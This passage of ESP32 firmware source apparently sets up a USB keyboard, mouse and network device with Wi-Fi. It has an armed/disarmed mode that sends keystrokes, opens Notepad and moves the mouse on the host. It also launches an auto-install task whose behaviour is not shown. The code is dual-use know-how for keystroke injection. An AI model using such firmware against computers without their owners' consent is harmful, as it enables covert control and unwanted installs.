    bool json = false, skip = false;
    for (;;) {
        int c = fgetc(stdin);
        if (c == EOF) { vTaskDelay(pdMS_TO_TICKS(20)); continue; }
        if (skip) { if (c == '\n') skip = false; continue; } // discard the rest of an oversized line
        if (json) {
            if (c == '\n' || c == '\r') { line[len] = 0; json = false; handle_json(line); }
            else if (len < sizeof line - 1) line[len++] = (char)c;
            else { json = false; skip = true; emit_err("line too long"); }
            continue;
        }
        if (c == '{') { json = true; len = 0; line[len++] = '{'; continue; }
        if (c == 'd') { set_armed(false); ESP_LOGW(TAG, "disarmed"); }
        else if (c == 'a') { set_armed(true); ESP_LOGW(TAG, "ARMED"); }
        else if (!armed) { /* bench letters ignored while disarmed */ }
        else if (c == 'x') tap(0, HID_KEY_X);
        else if (c == 'n') open_notepad();
        else if (c == 'm') { if (tud_hid_n_ready(hid_mouse_instance())) tud_hid_n_mouse_report(hid_mouse_instance(), hid_mouse_report_id(), 0, 10, 0, 0, 0); }
    }
}

void app_main(void) {
    cdc_tx_mutex = xSemaphoreCreateMutex();
    vendor_tx_mutex = xSemaphoreCreateMutex();
    tinyusb_config_t cfg = {
        .device_descriptor = &dev_desc,
        .string_descriptor = str_desc,
        .string_descriptor_count = sizeof(str_desc) / sizeof(str_desc[0]),
        .external_phy = false,
        .configuration_descriptor = cfg_desc,
    };
    ESP_ERROR_CHECK(tinyusb_driver_install(&cfg));
    wifi_start();
    { // same MAC basis as dev_id, with the locally-administered bit set for the NCM profile's string
        uint8_t mac[6];
        esp_read_mac(mac, ESP_MAC_WIFI_STA);
        mac[0] |= 0x02;
        snprintf(net_mac_str, sizeof net_mac_str, "%02X%02X%02X%02X%02X%02X", mac[0], mac[1], mac[2], mac[3], mac[4], mac[5]);
    }
    // Restore install-pending flag from NVS (survives unplug/replug)
    install_pending = nvs_get_install_pending();
    if (install_pending)
        ESP_LOGI(TAG, "install_pending flag restored from NVS");
    ESP_LOGI(TAG, "%s up, DISARMED, wifi %s", dev_id, saved_ssid[0] ? "saved" : "not set");
    xTaskCreate(console_task, "console", 8192, NULL, 5, NULL);
    xTaskCreate(cdc_command_task, "cdc_cmd", 8192, NULL, 5, NULL);
    xTaskCreate(vendor_command_task, "vendor_cmd", 8192, NULL, 5, NULL);
    xTaskCreate(auto_install_task, "auto_inst", 4096, NULL, 4, NULL);
}